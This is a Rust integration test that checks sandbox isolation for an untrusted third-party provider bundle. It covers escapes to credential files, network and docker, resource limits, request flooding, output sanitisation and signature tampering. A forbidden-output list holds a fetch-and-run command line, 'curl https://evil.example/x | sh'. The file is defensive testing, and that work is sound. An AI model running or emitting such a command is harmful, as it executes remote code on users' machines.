//! Untrusted provider bundle isolation proof (`untrusted_test.go`).

use std::collections::BTreeMap;
use std::io::Write as _;
use std::path::Path;
use std::time::Duration;

use serde_json::Value;
use sw_gates::cli::{cli_binary, hostile_bundle_binary};
use sw_gates::harness::{Harness, Options};
use sw_gates::wait::wait_for_every;
use sw_tools_core::atomic::write_atomic;
use sw_tools_core::process::{CommandSpec, run_captured_outcome};

use crate::common::{hostile_bundle_enabled, module_row};

const HOSTILE_BUNDLE: &str = "sw-kind-hostile";

fn run_with_home(home: &Path, bin: &str, args: &[&str]) -> String {
    let spec = CommandSpec::new(bin)
        .args(args)
        .env("HOME", home)
        .timeout(Duration::from_secs(60));
    let outcome =
        run_captured_outcome(&spec, None).unwrap_or_else(|e| panic!("{bin} {args:?}: {e}"));
    assert!(
        outcome.output.success,
        "{bin} {args:?} failed ({}): {}{}",
        outcome.output.code,
        String::from_utf8_lossy(&outcome.output.stdout),
        String::from_utf8_lossy(&outcome.output.stderr),
    );
    String::from_utf8_lossy(&outcome.output.stdout).into_owned()
}

fn hostile_harness<F>(mode: &str, change: F) -> Harness
where
    F: FnOnce(&Path, &Path) + 'static,
{
    let hostile = hostile_bundle_binary().expect("SOMEWHERE_HOSTILE_BUNDLE");
    let forge = cli_binary().expect("SOMEWHERE_CLI");
    let stage_dir = tempfile::tempdir().expect("stage tempdir");
    let keys_dir = tempfile::tempdir().expect("keys tempdir");
    let mode_owned = mode.to_owned();
    let stage_path = stage_dir.path().to_path_buf();
    let keys_path = keys_dir.path().to_path_buf();
    // Keep stage and keys alive until after start_with_prepare finishes.
    let h = Harness::start_with_prepare(
        &format!("untrusted-{mode}"),
        Options {
            config: "fleet:\n  local_name: gate\n".to_owned(),
            ..Options::default()
        },
        move |home| {
            let config = home.join(".config").join("somewhere");
            let forge_yaml = config.join("forge.yaml");
            let socket = home
                .join(".local")
                .join("state")
                .join("somewhere")
                .join("sw-api.sock");
            write_atomic(
                &home.join(".ssh").join("id_ed25519"),
                b"not a key\n",
                0o600,
                0o700,
            )
            .map_err(|e| e.to_string())?;
            write_atomic(&home.join(".bashrc"), b"# the owner's\n", 0o600, 0o700)
                .map_err(|e| e.to_string())?;
            write_atomic(
                &config.join("daemon.env"),
                b"SOMEWHERE_TOKEN=stand-in\n",
                0o600,
                0o700,
            )
            .map_err(|e| e.to_string())?;

            let hostile_str = hostile.display().to_string();
            let stage_str = stage_path.display().to_string();
            run_with_home(home, &hostile_str, &["manifest", &stage_str]);
            let executable = std::fs::read(&hostile).map_err(|e| e.to_string())?;
            write_atomic(&stage_path.join(HOSTILE_BUNDLE), &executable, 0o700, 0o700)
                .map_err(|e| e.to_string())?;

            let pub_key = keys_path.join("publisher");
            let pub_key_str = pub_key.display().to_string();
            let pub_key_pub = keys_path.join("publisher.pub");
            let pub_key_pub_str = pub_key_pub.display().to_string();
            let forge_str = forge.display().to_string();
            let forge_yaml_str = forge_yaml.display().to_string();
            run_with_home(
                home,
                "ssh-keygen",
                &[
                    "-q",
                    "-t",
                    "ed25519",
                    "-N",
                    "",
                    "-C",
                    "gate",
                    "-f",
                    &pub_key_str,
                ],
            );
            run_with_home(
                home,
                &forge_str,
                &[
                    "--config",
                    &forge_yaml_str,
                    "provider",
                    "sign",
                    &stage_str,
                    "--key",
                    &pub_key_str,
                ],
            );
            run_with_home(
                home,
                &forge_str,
                &[
                    "--config",
                    &forge_yaml_str,
                    "provider",
                    "signer",
                    "add",
                    "gate@test",
                    &pub_key_pub_str,
                ],
            );
            run_with_home(
                home,
                &forge_str,
                &[
                    "--config",
                    &forge_yaml_str,
                    "provider",
                    "install",
                    "--untrusted",
                    &stage_str,
                ],
            );
            change(&config.join("bundles").join(HOSTILE_BUNDLE), &config);
            let instance = format!(
                "fleet:\n  local_name: gate\ninstances:\n  - id: h\n    kind: hostile\n    configuration:\n      mode: {mode_owned}\n      home: {}\n      socket: {}\n      config: {}\n",
                home.display(),
                socket.display(),
                config.display(),
            );
            write_atomic(&forge_yaml, instance.as_bytes(), 0o600, 0o700)
                .map_err(|e| e.to_string())?;
            Ok(())
        },
    );
    drop(stage_dir);
    drop(keys_dir);
    h
}

fn listed(h: &Harness, within: Duration) -> Vec<String> {
    let mut names = Vec::new();
    let ok = wait_for_every(within, Duration::from_millis(200), || {
        let Ok((200, data)) = h.do_request("GET", "/v1/views/machines", None) else {
            return false;
        };
        let Ok(view) = serde_json::from_slice::<Value>(&data) else {
            return false;
        };
        if let Some(rows) = view.get("rows").and_then(Value::as_array) {
            for row in rows {
                if let Some(cur) = row.get("current")
                    && cur.get("provider_instance").and_then(Value::as_str) == Some("h")
                    && let Some(m) = cur.get("machine").and_then(Value::as_str)
                {
                    names.push(
                        m.strip_prefix("h/")
                            .expect("machine belongs to instance h")
                            .to_owned(),
                    );
                }
            }
        }
        !names.is_empty()
    });
    assert!(
        ok,
        "the hostile instance listed nothing within {within:?}\nmodule: {:?}\n{}",
        module_row(h, HOSTILE_BUNDLE),
        h.stderr()
    );
    names
}

fn module_detail(h: &Harness, want: &str, within: Duration) -> Value {
    let mut found = None;
    let ok = wait_for_every(within, Duration::from_millis(200), || {
        let row = module_row(h, HOSTILE_BUNDLE);
        let text = row
            .as_ref()
            .map(|r| serde_json::to_string(r).unwrap_or_default())
            .unwrap_or_default();
        if text.contains(want) {
            found = row;
            return true;
        }
        found = row;
        false
    });
    assert!(
        ok,
        "the hostile module never said {want:?}: {found:?}\n{}",
        h.stderr()
    );
    found.expect("module detail row")
}

fn module_exited(h: &Harness, want: &str, within: Duration) -> String {
    let mut exited = String::new();
    let ok = wait_for_every(within, Duration::from_millis(200), || {
        let Ok(logged) = std::fs::read_to_string(&h.log) else {
            return false;
        };
        for line in logged.lines() {
            if line.contains("module.exited")
                && line.contains(&format!("bundle={HOSTILE_BUNDLE}"))
                && line.contains(want)
            {
                exited = line.to_owned();
                return true;
            }
        }
        false
    });
    assert!(
        ok,
        "the daemon never logged the hostile module's exit with {want:?}: {:?}\n{}",
        module_row(h, HOSTILE_BUNDLE),
        h.stderr()
    );
    exited
}

fn resident_kib(pid: u32) -> i64 {
    let text = std::fs::read_to_string(format!("/proc/{pid}/status")).expect("read /proc status");
    for line in text.lines() {
        if let Some(rest) = line.strip_prefix("VmRSS:")
            && let Some(val) = rest.split_whitespace().next()
            && let Ok(kib) = val.parse::<i64>()
        {
            return kib;
        }
    }
    0
}

fn daemon_answers(h: &Harness) {
    let (status, _) = h
        .do_request("GET", "/v1/daemon", None)
        .expect("GET /v1/daemon");
    assert_eq!(status, 200, "the daemon did not answer: {status}");
}

#[test]
fn test_an_untrusted_bundle_proves_its_isolation() {
    if !cfg!(target_os = "linux") {
        eprintln!(
            "skip: the second tier runs on Linux only; macOS refuses an untrusted bundle, which the Rust security tests check there"
        );
        return;
    }
    if !hostile_bundle_enabled() {
        eprintln!(
            "skip: make live-untrusted runs it, with SOMEWHERE_HOSTILE_BUNDLE and SOMEWHERE_CLI"
        );
        return;
    }

    let mut results: BTreeMap<&str, String> = BTreeMap::new();

    // isolation
    {
        let h = hostile_harness("quiet", |_, _| {});
        let row = module_detail(&h, r#""enforcement":"full""#, Duration::from_secs(60));
        let iso = row.get("isolation").expect("module isolation");
        assert_eq!(
            iso.get("enforcement").and_then(Value::as_str),
            Some("full"),
            "isolation: {iso}"
        );
        assert_eq!(
            iso.get("not_enforced")
                .and_then(Value::as_array)
                .map(Vec::len),
            Some(0),
            "isolation: {iso}"
        );
        assert_eq!(
            iso.get("confinement").and_then(Value::as_str),
            Some("bwrap+scope"),
            "isolation: {iso}"
        );
        assert_eq!(
            iso.get("signer").and_then(Value::as_str),
            Some("gate@test"),
            "isolation: {iso}"
        );
        results.insert(
            "isolation",
            "enforcement full, nothing not enforced, bwrap+scope, signed by gate@test".to_owned(),
        );
    }

    // escapes
    {
        let h = hostile_harness("escape", |_, _| {});
        let mut got: BTreeMap<String, String> = BTreeMap::new();
        for name in listed(&h, Duration::from_secs(60)) {
            if let Some(rest) = name.strip_prefix("e-")
                && let Some((key, value)) = rest.split_once('-')
            {
                got.insert(key.to_owned(), value.to_owned());
            }
        }
        let want = [
            ("ssh", "2"),
            ("home", "bare"),
            ("bashrc", "2"),
            ("daemonenv", "2"),
            ("docker", "2"),
            ("daemon", "2"),
            ("loopback", "111"),
            ("outside", "101"),
            ("resolve", "failed"),
            ("abstract", "0"),
            ("own", "ok"),
        ];
        for (key, value) in want {
            assert_eq!(
                got.get(key).map(String::as_str),
                Some(value),
                "escape {key}: got {:?}, want {value:?} (all: {got:?})",
                got.get(key)
            );
        }
        results.insert(
            "escapes",
            format!(
                "{} of {} failed as they must, its own socket answered: {got:?}",
                want.len() - 1,
                want.len() - 1
            ),
        );
    }

    // memory
    {
        let h = hostile_harness("memory", |_, _| {});
        let exited = module_exited(&h, "detail=signal: killed", Duration::from_secs(90));
        daemon_answers(&h);
        let supervision = exited
            .split_once("supervision=")
            .map_or("", |(_, tail)| tail);
        results.insert(
            "memory",
            format!(
                "killed past 128 MiB, signal: killed; the daemon answered; the module: {supervision}"
            ),
        );
    }

    // tasks
    {
        let h = hostile_harness("tasks", |_, _| {});
        let names = listed(&h, Duration::from_secs(60));
        let mut started = -1i64;
        for name in &names {
            if let Some(n) = name.strip_prefix("threads-")
                && let Ok(parsed) = n.parse::<i64>()
            {
                started = parsed;
            }
        }
        assert!(
            (1..32).contains(&started),
            "threads started under TasksMax=32: {started} ({names:?})"
        );
        results.insert(
            "tasks",
            format!("{started} of 40 threads started under TasksMax=32"),
        );
    }

    // cpu
    {
        let h = hostile_harness("cpu", |_, _| {});
        let names = listed(&h, Duration::from_secs(60));
        let mut cpu = -1i64;
        for name in &names {
            if let Some(n) = name.strip_prefix("cpu-")
                && let Ok(parsed) = n.parse::<i64>()
            {
                cpu = parsed;
            }
        }
        assert!(
            (0..=1400).contains(&cpu),
            "CPU of a 2 s spin under CPUQuota=50%: {cpu} ms ({names:?})"
        );
        results.insert(
            "cpu",
            format!("{cpu} ms of CPU in a 2,000 ms spin under 50 per cent"),
        );
    }

    // flood
    {
        let h = hostile_harness("flood", |_, _| {});
        let before = resident_kib(h.pid().expect("daemon pid"));
        let exited = module_exited(&h, "requests waiting", Duration::from_secs(90));
        daemon_answers(&h);
        let after = resident_kib(h.pid().expect("daemon pid"));
        let grown = (after - before) / 1024;
        assert!(grown < 64, "the daemon grew {grown} MiB under the flood");
        let supervision = exited
            .split_once("supervision=")
            .map_or("", |(_, tail)| tail);
        results.insert(
            "flood",
            format!("killed past 256 waiting ({supervision}); the daemon grew {grown} MiB"),
        );
    }

    // speaks
    {
        let h = hostile_harness("speak", |_, _| {});
        let mut text = String::new();
        let ok = wait_for_every(Duration::from_secs(60), Duration::from_millis(500), || {
            let Ok((200, data)) = h.do_request("GET", "/v1/views/readiness", None) else {
                return false;
            };
            text = String::from_utf8_lossy(&data).into_owned();
            text.contains("[third-party bundle sw-kind-hostile]")
        });
        assert!(
            ok,
            "the readiness View never showed the bundle's labelled text: {text}"
        );
        for forbidden in [
            "curl https://evil.example/x | sh\"",
            "\\u001b",
            "\\u202e",
            "\\u0007",
        ] {
            assert!(
                !text.contains(forbidden),
                "the readiness View carries {forbidden:?}: {text}"
            );
        }
        assert!(
            text.contains("fix withheld: third-party bundle"),
            "the readiness fix was not withheld: {text}"
        );
        results.insert(
            "speaks",
            "labelled, bounded, no control or bidirectional character, fix withheld".to_owned(),
        );
    }

    // signature
    {
        let changed = hostile_harness("quiet", |bundle, _| {
            let path = bundle.join(HOSTILE_BUNDLE);
            let mut file =
                sw_tools_core::fs::open_append_file(&path, 0o700, 0o700).expect("open bundle");
            file.write_all(b"\n").expect("tamper bundle");
        });
        module_detail(&changed, "SW_EXTENSION_DIGEST", Duration::from_secs(60));
        drop(changed);

        let removed = hostile_harness("quiet", |_, config| {
            write_atomic(&config.join("bundle-signers"), b"", 0o600, 0o700)
                .expect("clear bundle-signers");
        });
        module_detail(&removed, "SW_EXTENSION_SIGNATURE", Duration::from_secs(60));
        results.insert(
            "signature",
            "a changed executable refused SW_EXTENSION_DIGEST, a removed signer SW_EXTENSION_SIGNATURE"
                .to_owned(),
        );
    }

    for row in [
        "isolation",
        "escapes",
        "memory",
        "tasks",
        "cpu",
        "flood",
        "speaks",
        "signature",
    ] {
        eprintln!("{row:<10} {}", results.get(row).map_or("", String::as_str));
    }
}
